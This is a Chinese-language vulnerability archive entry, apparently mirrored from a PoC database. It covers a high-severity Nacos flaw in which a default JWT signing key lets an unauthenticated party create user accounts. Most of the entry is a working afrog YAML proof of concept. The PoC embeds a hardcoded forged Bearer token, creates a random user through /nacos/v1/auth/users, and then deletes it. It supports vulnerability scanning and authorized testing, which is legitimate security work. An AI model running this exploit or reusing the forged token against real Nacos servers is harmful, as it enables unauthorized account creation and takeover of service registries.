---
title: 'nacos-token-create-user: Nacos 默认密钥创建用户'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-token-create-user.yaml
biupoc_url: https://poc.biu.life/ti/COr2A5Ga0av6eXdDpThk_6g1_Pa8ZlRPgs2vckIATUBBhX7cQhbtniT1KHOQtz_4MQi--ArnS51RsTqRLca2PSzVdUw3cMDlhlp1C5nb-Q
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://nacos.io/blog/faq/nacos-user-question-history15141/
- https://nacos.io/docs/latest/guide/user/auth/
- https://nacos.io/en-us/docs/v2/guide/user/auth.html
- https://nacos.io/en-us/docs/auth.html
- https://github.com/alibaba/nacos/blob/develop/distribution/conf/application.properties
- https://nacos.io/en/docs/quickstart/quick-start
- https://www.cnblogs.com/BeiJiuGuRen/p/17446574.html
- https://www.hxstrive.com/subject/spring_cloud_alibaba_nacos/2512.htm
- https://nacos.io/blog/faq/nacos-user-question-history13407/
---

# nacos-token-create-user: Nacos 默认密钥创建用户

> 数据来源：[BiuPoC](https://poc.biu.life/ti/COr2A5Ga0av6eXdDpThk_6g1_Pa8ZlRPgs2vckIATUBBhX7cQhbtniT1KHOQtz_4MQi--ArnS51RsTqRLca2PSzVdUw3cMDlhlp1C5nb-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos 默认密钥创建用户

## PoC

```yaml
id: nacos-token-create-user

info:
  name: Nacos 默认密钥创建用户
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Nacos 默认密钥创建用户
  tags: nacos,rce
  created: 2024/07/20

set:
  token: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6MTY5ODg5NDcyN30.feetKmWoPnMkAebjkNnyuKo6c21_hzTgu0dfNqbdpZQ
  randuser: randomLowercase(6)
  randpass: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /nacos/v1/auth/users
      headers:
        Authorization: Bearer {{token}}
      body: username={{randuser}}&password={{randpass}}
    expression: response.status == 200 && response.body.bcontains(b'"code":') && response.body.bcontains(b'"message":') && response.body.bcontains(b'"data":') && response.body.bcontains(b'create user ok!')
  r1:
    request:
      method: DELETE
      path: /nacos/v1/auth/users?username={{randuser}}
      headers:
        Authorization: Bearer {{token}}
    expression: true
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_nacos-token-create-user-nacos-默认密钥创建用户.yaml`](../../pocs/2025/2025_nacos-token-create-user-nacos-默认密钥创建用户.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-token-create-user.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://nacos.io/blog/faq/nacos-user-question-history15141/
- https://nacos.io/docs/latest/guide/user/auth/
- https://nacos.io/en-us/docs/v2/guide/user/auth.html
- https://nacos.io/en-us/docs/auth.html
- https://github.com/alibaba/nacos/blob/develop/distribution/conf/application.properties
- https://nacos.io/en/docs/quickstart/quick-start
- https://www.cnblogs.com/BeiJiuGuRen/p/17446574.html
- https://www.hxstrive.com/subject/spring_cloud_alibaba_nacos/2512.htm
- https://nacos.io/blog/faq/nacos-user-question-history13407/
